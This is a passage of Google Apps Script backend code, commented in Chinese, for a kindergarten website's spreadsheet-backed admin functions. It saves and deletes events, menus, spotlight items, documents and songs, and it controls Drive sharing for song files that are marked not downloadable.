    if (promptColIndex === -1) promptColIndex = headers.indexOf('行事曆提示');
    if (promptColIndex === -1) {
      const catMinorCol = headers.indexOf('categoryMinor');
      if (catMinorCol > -1) {
        sheet.insertColumnAfter(catMinorCol + 1);
        sheet.getRange(1, catMinorCol + 2).setValue('calendarPrompt');
        headers.splice(catMinorCol + 1, 0, 'calendarPrompt');
      } else {
        sheet.getRange(1, headers.length + 1).setValue('calendarPrompt');
        headers.push('calendarPrompt');
      }
    }

    // 特殊活動章：stamp 欄（Y＝發特殊章）。只有前端有送 stamp 時才新增欄位、才改；舊版前端沒帶就保留原本的值
    const stampSent = eventData.stamp !== undefined;
    if (stampSent && headers.indexOf('stamp') === -1) {
      sheet.getRange(1, headers.length + 1).setValue('stamp').setFontWeight('bold');
      headers.push('stamp');
    }

    const idIndex = headers.indexOf('id');
    const id = eventData.id || ('EV-' + Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMddHHmmss'));
    const promptVal = (eventData.calendarPrompt || eventData['行事曆提示'] || '').trim();

    let foundRow = -1;
    let existingCatMajor = '';
    let existingCatMinor = '';
    let existingStamp = '';
    if (eventData.id) {
      for (let i = 1; i < data.length; i++) {
        if (String(data[i][idIndex]) === String(eventData.id)) {
          foundRow = i + 1;
          const majIdx = headers.indexOf('categoryMajor');
          if (majIdx > -1) existingCatMajor = String(data[i][majIdx] || '').trim();
          const minIdx = headers.indexOf('categoryMinor');
          if (minIdx > -1) existingCatMinor = String(data[i][minIdx] || '').trim();
          const stIdx = headers.indexOf('stamp');
          if (stIdx > -1 && stIdx < data[i].length) existingStamp = data[i][stIdx];
          break;
        }
      }
    }

    const inputCatMajor = (eventData.categoryMajor || eventData['活動類別 (大項)'] || eventData.category || '').trim();
    const inputCatMinor = (eventData.categoryMinor || eventData['活動類別 (細項)'] || '').trim();

    const fieldMap = {
      id: id,
      date: eventData.date || '',
      endDate: eventData.endDate || '',
      title: eventData.title || '',
      target: eventData.target || '全園',
      categoryMajor: inputCatMajor || existingCatMajor || '全園活動',
      categoryMinor: inputCatMinor,
      calendarPrompt: promptVal,
      '行事曆提示': promptVal,
      timeLocation: eventData.timeLocation || '',
      description: eventData.description || '',
      theme: eventData.theme || ''
    };
    if (headers.indexOf('stamp') > -1) fieldMap.stamp = stampSent ? (eventStamp_(eventData.stamp) ? 'Y' : '') : existingStamp;
    // 舊版單一 category 欄位相容
    if (headers.indexOf('category') > -1 && headers.indexOf('categoryMajor') === -1) {
      fieldMap['category'] = inputCatMajor || existingCatMajor || '全園活動';
    }

    const rowData = headers.map(h => fieldMap[h] !== undefined ? fieldMap[h] : (eventData[h] !== undefined ? eventData[h] : ''));

    if (foundRow > -1) {
      sheet.getRange(foundRow, 1, 1, rowData.length).setValues([rowData]);
    } else {
      sheet.appendRow(rowData);
    }

    clearAppDataCache_();
    return { success: true, message: '活動已儲存成功！' };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

/**
 * 刪除行事曆活動
 */
function deleteEvent(eventId, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const ss = getSpreadsheet_();
    const sheet = ss.getSheetByName('Events');
    const data = sheet.getDataRange().getValues();
    const idIndex = data[0].indexOf('id');

    for (let i = 1; i < data.length; i++) {
      if (String(data[i][idIndex]) === String(eventId)) {
        sheet.deleteRow(i + 1);
        clearAppDataCache_();
        return { success: true, message: '活動已成功刪除！' };
      }
    }
    return { success: false, error: '找不到該活動編號' };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

/**
 * 儲存/編輯 當日菜單
 */
function saveMenu(menuData, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const ss = getSpreadsheet_();
    const sheet = ss.getSheetByName('Menus');
    const data = sheet.getDataRange().getValues();
    const dateIndex = data[0].indexOf('date');

    const rowData = [
      menuData.date || '',
      menuData.morningSnack || '',
      menuData.fruit || '',
      menuData.lunchStaple || '',
      menuData.lunchMain || '',
      menuData.lunchSide1 || '',
      menuData.lunchSide2 || '',
      menuData.lunchSoup || '',
      menuData.afternoonSnack || '',
      menuData.nutrients || '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類',
      menuData.note || ''
    ];

    let foundRow = -1;
    for (let i = 1; i < data.length; i++) {
      const cellDate = normalizeDateString_(data[i][dateIndex]);
      if (cellDate === menuData.date) {
        foundRow = i + 1;
        break;
      }
    }

    if (foundRow > -1) {
      sheet.getRange(foundRow, 1, 1, rowData.length).setValues([rowData]);
    } else {
      sheet.appendRow(rowData);
    }

    clearAppDataCache_();
    return { success: true, message: '菜單已儲存成功！' };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

/**
 * 刪除當日菜單
 */
function deleteMenu(dateStr, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const ss = getSpreadsheet_();
    const sheet = ss.getSheetByName('Menus');
    const data = sheet.getDataRange().getValues();
    const dateIndex = data[0].indexOf('date');

    for (let i = 1; i < data.length; i++) {
      if (normalizeDateString_(data[i][dateIndex]) === dateStr) {
        sheet.deleteRow(i + 1);
        clearAppDataCache_();
        return { success: true, message: '菜單已成功刪除！' };
      }
    }
    return { success: false, error: '找不到該日期菜單' };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

/**
 * 確保 Spotlight 工作表包含所有必要欄位（相容舊版資料庫）
 */
function ensureSpotlightSheetHeaders_(sheet) {
  if (!sheet) return;
  const data = sheet.getDataRange().getValues();
  const required = ['id', 'title', 'subtitle', 'imageUrl', 'mediaType', 'tags', 'bulletPoints', 'startDate', 'endDate', 'duration', 'priority', 'status'];
  if (data.length === 0 || !data[0] || data[0].length === 0) {
    sheet.appendRow(required);
    sheet.getRange(1, 1, 1, required.length).setFontWeight('bold').setBackground('#CCFBF1');
    return;
  }
  const headers = data[0].map(h => String(h).trim());
  let added = false;
  required.forEach(col => {
    if (headers.indexOf(col) === -1) {
      sheet.getRange(1, headers.length + 1).setValue(col);
      headers.push(col);
      added = true;
    }
  });
  if (added) {
    sheet.getRange(1, 1, 1, headers.length).setFontWeight('bold');
  }
  const pCol = headers.indexOf('priority');
  if (pCol > -1 && sheet.getLastRow() > 1) {
    sheet.getRange(2, pCol + 1, sheet.getLastRow() - 1, 1).setNumberFormat('0');
  }
}

/** 焦點活動順位寫入試算表的值：正整數＝順位；空白、0、非數字＝沒有順位（空字串，工作表排序時排在最後）。 */
function spotlightPriorityCell_(v) {
  const n = Number(v);
  return (isFinite(n) && n > 0) ? Math.floor(n) : '';
}

/**
 * 儲存/編輯 Spotlight 重點活動（支援排程、秒數、多活動）
 */
function saveSpotlight(spData, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const imgCheck = checkStoredUrl_(spData && spData.imageUrl, { allowRelative: true });
    if (imgCheck.error) return { success: false, error: '「圖片網址」' + imgCheck.error };
    if (spData) spData.imageUrl = imgCheck.value;
    const ss = getSpreadsheet_();
    let sheet = ss.getSheetByName('Spotlight');
    if (!sheet) sheet = ss.insertSheet('Spotlight');
    ensureSpotlightSheetHeaders_(sheet);

    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(h => String(h).trim());
    const idIndex = headers.indexOf('id');

    const id = spData.id || ('SP-' + Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMddHHmmss'));
    const fieldMap = {
      id: id,
      title: spData.title || '',
      subtitle: spData.subtitle || '',
      imageUrl: spData.imageUrl || '',
      mediaType: spData.mediaType || 'image',
      tags: spData.tags || '',
      bulletPoints: spData.bulletPoints || '',
      startDate: spData.startDate || '',
      endDate: spData.endDate || '',
      duration: Number(spData.duration) || 5,
      priority: spotlightPriorityCell_(spData.priority),
      status: spData.status || '啟用'
    };

    const rowData = headers.map(h => fieldMap[h] !== undefined ? fieldMap[h] : (spData[h] !== undefined ? spData[h] : ''));

    let foundRow = -1;
    if (spData.id) {
      for (let i = 1; i < data.length; i++) {
        if (String(data[i][idIndex]) === String(spData.id)) {
          foundRow = i + 1;
          break;
        }
      }
    }

    if (foundRow > -1) {
      sheet.getRange(foundRow, 1, 1, rowData.length).setValues([rowData]);
    } else {
      sheet.appendRow(rowData);
    }

    clearAppDataCache_();
    return { success: true, message: 'Spotlight 重點活動儲存成功！', id: id };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

/**
 * 刪除 Spotlight
 */
function deleteSpotlight(spId, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const ss = getSpreadsheet_();
    const sheet = ss.getSheetByName('Spotlight');
    const data = sheet.getDataRange().getValues();
    const idIndex = data[0].indexOf('id');

    for (let i = 1; i < data.length; i++) {
      if (String(data[i][idIndex]) === String(spId)) {
        sheet.deleteRow(i + 1);
        clearAppDataCache_();
        return { success: true, message: 'Spotlight 已成功刪除！' };
      }
    }
    return { success: false, error: '找不到該 Spotlight 編號' };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

/**
 * 批次更新 Spotlight 輪播順序
 */
function updateSpotlightsOrder(orderList, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const ss = getSpreadsheet_();
    let sheet = ss.getSheetByName('Spotlight');
    if (!sheet) return { success: false, error: '找不到 Spotlight 工作表' };
    ensureSpotlightSheetHeaders_(sheet);

    const data = sheet.getDataRange().getValues();
    if (data.length <= 1) return { success: true, message: '無資料需更新' };

    const headers = data[0].map(h => String(h).trim());
    const idIndex = headers.indexOf('id');
    const priorityIndex = headers.indexOf('priority');
    if (idIndex === -1 || priorityIndex === -1) {
      return { success: false, error: '找不到 id 或 priority 欄位' };
    }

    // 順位只屬於「播映中」的活動：空白（或 0、非數字）＝沒有順位，會把該列的 priority 清空
    const orderMap = {};
    if (Array.isArray(orderList)) {
      orderList.forEach(item => {
        if (item && item.id) {
          orderMap[String(item.id)] = spotlightPriorityCell_(item.priority);
        }
      });
    }

    for (let i = 1; i < data.length; i++) {
      const rowId = String(data[i][idIndex]);
      if (orderMap[rowId] !== undefined) {
        const cell = sheet.getRange(i + 1, priorityIndex + 1);
        cell.setNumberFormat('0');
        cell.setValue(orderMap[rowId]);
      }
    }

    // 將 Spotlight 工作表依 priority (第 priorityIndex + 1 欄) 升冪排序
    if (data.length > 2) {
      sheet.getRange(2, 1, data.length - 1, headers.length).sort({ column: priorityIndex + 1, ascending: true });
    }

    clearAppDataCache_();
    return { success: true, message: 'Spotlight 輪播順序已成功更新！' };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

/**
 * 文件是否「釘選置頂」：Docs 工作表的 pinned 欄。Y／TRUE／是／1／✓ 都算（老師在試算表手填也可以），其他一律不算。
 */
function docPinned_(v) {
  if (v === true || v === 1) return true;
  const t = String(v === undefined || v === null ? '' : v).trim().toLowerCase();
  return t === 'y' || t === 'true' || t === '是' || t === '1' || t === '✓';
}

/**
 * 活動是否「發特殊章」：Events 工作表的 stamp 欄。判斷方式與文件釘選相同（Y／TRUE／是／1／✓）。
 */
function eventStamp_(v) {
  return docPinned_(v);
}

/**
 * 儲存/更新常用文件紀錄 (支援前台即時編輯與雲端同步)
 */
function saveDoc(docData, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    // 先驗證檔案清單（有一筆不對就整份拒絕、什麼都不寫）；沒帶 files 的是舊版前端
    let filesNorm = null;
    if (docData && docData.files !== undefined) {
      const n = normalizeDocFiles_(docData.files);
      if (n.error) return { success: false, error: n.error };
      filesNorm = n.files;
    }
    const dlCheck = checkStoredUrl_(docData && docData.downloadUrl);
    if (dlCheck.error) return { success: false, error: '「下載或雲端連結」' + dlCheck.error };
    if (docData) docData.downloadUrl = dlCheck.value;
    const filesJson = filesNorm && filesNorm.length ? JSON.stringify(filesNorm) : '';
    if (filesJson.length > 45000) return { success: false, error: '檔案清單太長，請減少檔案數量或縮短檔名' };

    const ss = getSpreadsheet_();
    let sheet = ss.getSheetByName('Docs');
    if (!sheet) sheet = ss.insertSheet('Docs');

    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(function(h) { return String(h).trim(); });
    const idIndex = headers.indexOf('id');
    const todayStr = Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyy-MM-dd');

    // 確保 fileExtension 欄位存在於 Docs 工作表
    let extColIdx = headers.indexOf('fileExtension');
    if (extColIdx === -1) {
      sheet.insertColumnAfter(headers.length);
      sheet.getRange(1, headers.length + 1).setValue('fileExtension').setFontWeight('bold');
      headers.push('fileExtension');
    }

    // 確保 files 欄位存在
    if (headers.indexOf('files') === -1) {
      sheet.insertColumnAfter(headers.length);
      sheet.getRange(1, headers.length + 1).setValue('files').setFontWeight('bold');
      headers.push('files');
    }

    // 釘選置頂：pinned 欄（Y＝釘選）。只有前端有送 pinned 時才新增欄位、才改；舊版前端沒帶就維持原樣
    const pinSent = docData.pinned !== undefined;
    if (pinSent && headers.indexOf('pinned') === -1) {
      sheet.insertColumnAfter(headers.length);
      sheet.getRange(1, headers.length + 1).setValue('pinned').setFontWeight('bold');
      headers.push('pinned');
    }

    let ext = docData.fileExtension || '';
    if (!ext && docData.fileName) {
      const m = String(docData.fileName).match(/\.([a-zA-Z0-9]+)$/);
      if (m) ext = m[1].toLowerCase();
    }

    const id = docData.id || ('DOC-' + Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMddHHmmss'));
    const fieldMap = {
      id: id,
      fileName: docData.fileName || '',
      fileExtension: ext || 'pdf',
      category: docData.category || '一般文件',
      description: docData.description || '',
      driveFileId: docData.driveFileId || '',
      downloadUrl: docData.downloadUrl || '',
      updatedAt: docData.updatedAt || todayStr,
      files: filesJson
    };
    if (pinSent) fieldMap.pinned = docPinned_(docData.pinned) ? 'Y' : '';
    // 有檔案清單：舊的單檔欄位同步成第一個檔案
    if (filesNorm && filesNorm.length) {
      fieldMap.fileExtension = filesNorm[0].ext;
      fieldMap.driveFileId = filesNorm[0].driveFileId;
      fieldMap.downloadUrl = filesNorm[0].downloadUrl;
    }

    let targetRow = -1;
    if (idIndex !== -1) {
      for (let i = 1; i < data.length; i++) {
        if (String(data[i][idIndex]) === String(id)) {
          targetRow = i + 1;
          break;
        }
      }
    }

    // 舊版前端（沒帶 files）：連結沒變就保留既有的 files（只是改說明之類）；連結變了就清空，否則前台會顯示過期的檔案
    if (filesNorm === null && targetRow > -1) {
      const old = data[targetRow - 1];
      const cellOf = function(h) { const k = headers.indexOf(h); return k > -1 && k < old.length ? String(old[k] || '') : ''; };
      if (parseDocFiles_(cellOf('files')).length > 0 &&
          String(docData.driveFileId || '') === cellOf('driveFileId') && String(docData.downloadUrl || '') === cellOf('downloadUrl')) {
        delete fieldMap.files;
      }
    }

    if (targetRow > -1) {
      headers.forEach(function(h, colIdx) {
        if (fieldMap[h] !== undefined) {
          sheet.getRange(targetRow, colIdx + 1).setValue(fieldMap[h]);
        }
      });
      clearAppDataCache_();
      return { success: true, message: '文件資訊已成功更新！' };
    } else {
      const newRow = headers.map(function(h) { return fieldMap[h] !== undefined ? fieldMap[h] : ''; });
      sheet.appendRow(newRow);
      clearAppDataCache_();
      return { success: true, message: '新文件已成功加入清單！' };
    }
  } catch (err) {
    return { success: false, error: '儲存文件失敗: ' + err.toString() };
  }
}

/**
 * 刪除文件紀錄
 */
function deleteDoc(docId, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const ss = getSpreadsheet_();
    const sheet = ss.getSheetByName('Docs');
    if (!sheet) return { success: false, error: '找不到 Docs 工作表' };
    const data = sheet.getDataRange().getValues();
    if (!data || data.length <= 1) return { success: false, error: 'Docs 工作表無資料' };

    const headers = data[0].map(function(h) { return String(h || '').trim(); });
    const idIndex = headers.indexOf('id');
    const nameIndex = headers.indexOf('fileName');
    const driveIdIndex = headers.indexOf('driveFileId');

    const target = String(docId || '').trim();
    for (let i = 1; i < data.length; i++) {
      const rowId = idIndex !== -1 ? String(data[i][idIndex] || '').trim() : '';
      const rowDriveId = driveIdIndex !== -1 ? String(data[i][driveIdIndex] || '').trim() : '';
      const rowName = nameIndex !== -1 ? String(data[i][nameIndex] || '').trim() : '';

      if (
        (rowId && rowId === target) ||
        (rowDriveId && rowDriveId === target) ||
        (rowName && rowName === target)
      ) {
        sheet.deleteRow(i + 1);
        clearAppDataCache_();
        return { success: true, message: '文件已成功自清單移除！' };
      }
    }
    return { success: false, error: '找不到該文件編號 (' + target + ')' };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

// -------------------------------------------------------------
// 唱跳音符 (Songs)
// -------------------------------------------------------------

const SONG_HEADERS = ['id', 'category', 'title', 'youtubeUrl', 'youtubeId', 'duration', 'fileName', 'fileSize', 'driveFileId', 'downloadUrl', 'updatedAt', 'noDownload'];
// 「不開放下載」的歌曲，音樂檔會搬到這個「只有擁有者能開」的資料夾（建在雲端硬碟根目錄，不在公開的唱跳音符資料夾底下）
const SONG_PRIVATE_FOLDER_NAME = '唱跳音符_不開放下載';
const SONG_FILE_FIELDS = ['fileName', 'fileSize', 'driveFileId', 'downloadUrl'];

/** Songs!noDownload 欄是否表示「不開放下載」（勾選框的 TRUE，或 true／是／不開放 等寫法） */
function songNoDownload_(v) {
  if (v === true) return true;
  const t = String(v === undefined || v === null ? '' : v).trim().toLowerCase();
  return t === 'true' || t === '1' || t === 'yes' || t === 'y' || t === '是' || t === '不開放';
}

/**
 * 給「公開」資料（getAppData）用的歌曲：不開放下載的歌曲拿掉檔名、大小、檔案 ID、下載網址（前台就沒有下載圖示、也拿不到網址），
 * 只保留 noDownload: true；一般歌曲原樣（不帶 noDownload 欄，資料量不變）。不改動傳入的物件。
 */
function songPublicView_(song) {
  if (!song) return song;
  const c = Object.assign({}, song);
  if (songNoDownload_(song.noDownload)) {
    SONG_FILE_FIELDS.forEach(function(k) { delete c[k]; });
    c.noDownload = true;
  } else {
    delete c.noDownload;
  }
  return c;
}

/** 後台專用（需 token）：完整歌單，含不開放下載的歌曲的檔案資訊。公開的 getAppData 看不到這些。 */
function adminSongList(password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const d = getSongsData_();
    return { success: true, songs: d.songs.map(function(s) { return Object.assign({}, s, { noDownload: songNoDownload_(s.noDownload) }); }), categories: d.categories };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

function getSongPrivateFolder_() {
  const root = DriveApp.getRootFolder();
  const it = root.getFoldersByName(SONG_PRIVATE_FOLDER_NAME);
  const f = it.hasNext() ? it.next() : root.createFolder(SONG_PRIVATE_FOLDER_NAME);
  try { f.setSharing(DriveApp.Access.PRIVATE, DriveApp.Permission.NONE); } catch (e) {}
  return f;
}

/** 診斷資訊：檔案擁有者、目前執行者、檔案所在資料夾（失敗訊息用，讓人看得出是權限還是位置問題） */
function songFileDiag_(file) {
  const parts = [];
  try { parts.push('擁有者 ' + (file.getOwner() ? file.getOwner().getEmail() : '（無）')); } catch (e) { parts.push('擁有者未知'); }
  try { parts.push('執行者 ' + Session.getEffectiveUser().getEmail()); } catch (e) {}
  try {
    const names = [], it = file.getParents();
    while (it.hasNext()) names.push(it.next().getName());
    parts.push('所在資料夾 ' + (names.join('、') || '（無）'));
  } catch (e) {}
  return parts.join('，');
}

/**
 * 調整一個音樂檔的存取，並**讀回驗證**（不假設操作成功）：
 * blocked＝設為私人並搬到私人資料夾（唱跳音符資料夾本身是公開的，檔案放在裡面會繼承公開權限，所以只改檔案權限不夠）；
 * 否則搬回唱跳音符資料夾並設為「知道連結者可檢視」。每一步各自嘗試（一步失敗不影響其他步），最後確認實際狀態。
 * 回傳 { ok, error }；ok 只有在讀回的狀態符合目標時才為 true，error 帶失敗的步驟與診斷資訊。
 */
function applySongFileAccess_(fileId, blocked) {
  if (!fileId) return { ok: true };
  const problems = [];
  let file;
  try {
    file = DriveApp.getFileById(fileId);
  } catch (e) {
    console.error('applySongFileAccess_ getFileById ' + fileId + ': ' + e);
    return { ok: false, error: '無法開啟檔案（' + e + '）' };
  }
  if (blocked) {
    try { file.moveTo(getSongPrivateFolder_()); } catch (e) { problems.push('搬到私人資料夾失敗：' + e); }
    try { file.setSharing(DriveApp.Access.PRIVATE, DriveApp.Permission.NONE); } catch (e) { problems.push('設為私人失敗：' + e); }
  } else {
    try { file.moveTo(DriveApp.getFolderById(SONGS_FOLDER_ID)); } catch (e) { problems.push('搬回唱跳音符資料夾失敗：' + e); }
    try { file.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW); } catch (e) { problems.push('設為知道連結者可檢視失敗：' + e); }
  }
  // 讀回實際狀態
  let inPrivate = false, inSongs = false, access = '';
  try {
    const it = file.getParents();
    while (it.hasNext()) {
      const par = it.next();
      if (par.getId() === SONGS_FOLDER_ID) inSongs = true;
      if (par.getName() === SONG_PRIVATE_FOLDER_NAME) inPrivate = true;
    }
    access = String(file.getSharingAccess());
  } catch (e) { problems.push('讀回檔案狀態失敗：' + e); }
  const reached = blocked
    ? (inPrivate && !inSongs && access === String(DriveApp.Access.PRIVATE))
    : (inSongs && !inPrivate);
  if (reached) return { ok: true };
  const msg = (problems.length ? problems.join('；') + '。' : '') + '目前狀態：' + (inPrivate ? '在私人資料夾' : (inSongs ? '在唱跳音符（公開）資料夾' : '在其他位置')) + '、存取 ' + (access || '未知') + '。' + songFileDiag_(file);
  console.error('applySongFileAccess_ ' + fileId + ' blocked=' + blocked + ': ' + msg);
  return { ok: false, error: msg };
}

/**
 * 後台批次設定：把指定的歌曲設為不開放／開放（需 token）。**一律實際調整 Drive**（不因旗標已經是目標值就略過，
 * 這樣也能補救「旗標有、檔案還公開」的歌曲）。一次最多 10 首（Drive 搬移每首約 1～2 秒，前端分批呼叫）。
 * 旗標：設為不開放→一律寫入 TRUE（公開資料立刻不含網址，寧可多擋）；設為開放→只有 Drive 恢復成功才清除旗標（避免前台出現打不開的下載圖示）。
 */
function adminSongSetAccess(ids, blocked, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    if (!Array.isArray(ids) || ids.length === 0) return { success: false, error: '沒有選取歌曲' };
    if (ids.length > 10) return { success: false, error: '一次最多處理 10 首' };
    const sheet = ensureSongSheetsExist_().songSheet;
    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(function(h) { return String(h).trim(); });
    const idCol = headers.indexOf('id'), fileCol = headers.indexOf('driveFileId'), flagCol = headers.indexOf('noDownload'), titleCol = headers.indexOf('title');
    if (idCol < 0 || flagCol < 0) return { success: false, error: 'Songs 工作表缺少 id 或 noDownload 欄位' };
    const want = !!blocked;
    const results = [];
    ids.forEach(function(rawId) {
      const id = String(rawId);
      let r = -1;
      for (let i = 1; i < data.length; i++) { if (String(data[i][idCol]) === id) { r = i; break; } }
      if (r < 0) { results.push({ id: id, ok: false, error: '找不到這首歌曲' }); return; }
      const fileId = fileCol >= 0 ? String(data[r][fileCol] || '').trim() : '';
      const a = fileId ? applySongFileAccess_(fileId, want) : { ok: true };
      const keepBlocked = want ? true : !a.ok;     // 設為開放但 Drive 沒恢復成功 → 維持不開放
      sheet.getRange(r + 1, flagCol + 1).setValue(keepBlocked ? true : '');
      data[r][flagCol] = keepBlocked ? true : '';
      results.push({ id: id, title: titleCol >= 0 ? String(data[r][titleCol] || '') : '', ok: a.ok, noFile: !fileId, noDownload: keepBlocked, error: a.ok ? '' : a.error });
    });
    clearAppDataCache_();
    return { success: true, blocked: want, results: results };
  } catch (err) {
    return { success: false, error: String(err) };
  }
}

/** 讓所有「不開放」的歌曲的 Drive 檔案都確實是私人（試算表選單與批次共用；試算表上直接改旗標不會動 Drive，用這個補齊）。 */
function syncBlockedSongAccess_() {
  const sheet = ensureSongSheetsExist_().songSheet;
  const data = sheet.getDataRange().getValues();
  const headers = data[0].map(function(h) { return String(h).trim(); });
  const idCol = headers.indexOf('id'), fileCol = headers.indexOf('driveFileId'), flagCol = headers.indexOf('noDownload'), titleCol = headers.indexOf('title');
  const out = { total: 0, ok: 0, noFile: 0, failed: [] };
  for (let i = 1; i < data.length; i++) {
    if (!songNoDownload_(data[i][flagCol])) continue;
    out.total++;
    const fileId = String(data[i][fileCol] || '').trim();
    if (!fileId) { out.noFile++; continue; }
    const a = applySongFileAccess_(fileId, true);
    if (a.ok) out.ok++; else out.failed.push({ id: String(data[i][idCol]), title: String(data[i][titleCol] || ''), error: a.error });
  }
  clearAppDataCache_();
  return out;
}
const SONG_DEFAULT_CATEGORIES = ['兒歌', '律動舞蹈', '英文歌曲', '節慶歌曲', '安靜時光'];

/**
 * 確保 SongCategories（類別）與 Songs（歌曲清單）兩個工作表與欄位存在；缺少的欄位會自動補上
 */
function ensureSongSheetsExist_() {
  const ss = getSpreadsheet_();
  if (!ss) throw new Error('無法開啟 Google 試算表');

  let catSheet = ss.getSheetByName('SongCategories');
  if (!catSheet) {
    catSheet = ss.insertSheet('SongCategories');
    catSheet.appendRow(['categoryName']);
    catSheet.getRange(1, 1, 1, 1).setFontWeight('bold').setBackground('#FCE7F3');
    catSheet.getRange(2, 1, SONG_DEFAULT_CATEGORIES.length, 1).setValues(SONG_DEFAULT_CATEGORIES.map(function(c) { return [c]; }));
  }

  let songSheet = ss.getSheetByName('Songs');
  if (!songSheet) {
    songSheet = ss.insertSheet('Songs');
    songSheet.appendRow(SONG_HEADERS);
    songSheet.getRange(1, 1, 1, SONG_HEADERS.length).setFontWeight('bold').setBackground('#FCE7F3');
    songSheet.setFrozenRows(1);
  } else {
    // 舊表缺欄位時自動補齊
    const lastCol = Math.max(songSheet.getLastColumn(), 1);
    const headers = songSheet.getRange(1, 1, 1, lastCol).getValues()[0].map(function(h) { return String(h).trim(); });
    SONG_HEADERS.forEach(function(h) {
      if (headers.indexOf(h) === -1) {
        const col = headers.length + 1;
        songSheet.getRange(1, col).setValue(h).setFontWeight('bold').setBackground('#FCE7F3');
        headers.push(h);
      }
    });
  }
  return { songSheet: songSheet, catSheet: catSheet };
}

/**
 * 從 YouTube 連結解析 11 碼影片 ID（支援 watch / youtu.be / shorts / embed / live / music.youtube.com）
 */
function extractYouTubeId_(url) {
  const str = String(url || '').trim();
  if (!str) return '';
  let m = str.match(/youtu\.be\/([A-Za-z0-9_-]{11})/);
  if (m) return m[1];
  m = str.match(/[?&]v=([A-Za-z0-9_-]{11})/);
  if (m) return m[1];
  m = str.match(/youtube(?:-nocookie)?\.com\/(?:embed|shorts|live|v)\/([A-Za-z0-9_-]{11})/);
  if (m) return m[1];
  return '';
}

/**
 * 將總秒數格式化為 mm:ss 或 hh:mm:ss
 */
function formatSecondsToMmSs_(sec) {
  sec = Math.round(Number(sec) || 0);
  if (sec <= 0) return '';
  const h = Math.floor(sec / 3600);
  const m = Math.floor((sec % 3600) / 60);
  const s = sec % 60;
  if (h > 0) {
    return (h < 10 ? '0' : '') + h + ':' + (m < 10 ? '0' : '') + m + ':' + (s < 10 ? '0' : '') + s;
  }
  return (m < 10 ? '0' : '') + m + ':' + (s < 10 ? '0' : '') + s;
}

/**
 * 從 YouTube 影片頁面自動擷取影片長度（格式 mm:ss 或 hh:mm:ss）
 */
function fetchYouTubeDuration_(youtubeId) {
  if (!youtubeId) return '';
  try {
    const res = UrlFetchApp.fetch('https://www.youtube.com/watch?v=' + youtubeId, {
      muteHttpExceptions: true,
      headers: { 'User-Agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)' }
    });
    if (res.getResponseCode() === 200) {
      const content = res.getContentText();
      // 1. approxDurationMs: "84884"
      const m1 = content.match(/"approxDurationMs":"(\d+)"/);
      if (m1) {
        const sec = parseInt(m1[1], 10) / 1000;
        if (sec > 0) return formatSecondsToMmSs_(sec);
      }
      // 2. lengthSeconds: "85"
      const m2 = content.match(/"lengthSeconds":"(\d+)"/);
      if (m2) {
        const sec = parseInt(m2[1], 10);
        if (sec > 0) return formatSecondsToMmSs_(sec);
      }
      // 3. itemprop="duration" content="PT1M25S" / PT1H2M30S
      const m3 = content.match(/itemprop="duration"\s+content="PT(?:(\d+)H)?(?:(\d+)M)?(?:(\d+)S)?"/i);
      if (m3) {
        const h = parseInt(m3[1] || '0', 10);
        const m = parseInt(m3[2] || '0', 10);
        const s = parseInt(m3[3] || '0', 10);
        const sec = h * 3600 + m * 60 + s;
        if (sec > 0) return formatSecondsToMmSs_(sec);
      }
    }
  } catch (e) {
    console.warn('fetchYouTubeDuration failed for ' + youtubeId + ': ' + e);
  }
  return '';
}

/**
 * 批次修復與同步 Songs 工作表中所有歌曲的影片長度
 * 將儲存格格式設為純文字 (@)，並自動從 YouTube 抓取真實時長
 */
function syncAllSongDurations_(forceAll) {
  const sheets = ensureSongSheetsExist_();
  const sheet = sheets.songSheet;
  const data = sheet.getDataRange().getValues();
  if (data.length <= 1) return { success: true, updatedCount: 0 };

  const headers = data[0].map(function(h) { return String(h).trim(); });
  const idCol = headers.indexOf('id');
  const urlCol = headers.indexOf('youtubeUrl');
  const ytIdCol = headers.indexOf('youtubeId');
  const durCol = headers.indexOf('duration');

  if (durCol === -1) return { success: false, error: '未找到 duration 欄位' };

  // 將整欄 duration 格式先設為純文字
  try {
    sheet.getRange(2, durCol + 1, data.length - 1, 1).setNumberFormat('@');
  } catch (e) {}

  let updatedCount = 0;
  for (let r = 1; r < data.length; r++) {
    const row = data[r];
    const url = row[urlCol];
    let ytId = row[ytIdCol];
    if (!ytId && url) ytId = extractYouTubeId_(url);
    if (!ytId) continue;

    let curDur = String(row[durCol] || '').trim();
    if (row[durCol] instanceof Date) {
      const h = row[durCol].getHours();
      const m = row[durCol].getMinutes();
      const s = row[durCol].getSeconds();
      curDur = (h > 0 ? (h + ':') : '') + (m < 10 ? '0' : '') + m + ':' + (s < 10 ? '0' : '') + s;
    }

    // 若時長為空、為 1、為 00:01 或強制全部刷新
    const isInvalid = !curDur || curDur === '1' || curDur === '00:01' || curDur === '0:01' || curDur === '00:00';
    if (isInvalid || forceAll) {
      const realDur = fetchYouTubeDuration_(ytId);
      if (realDur) {
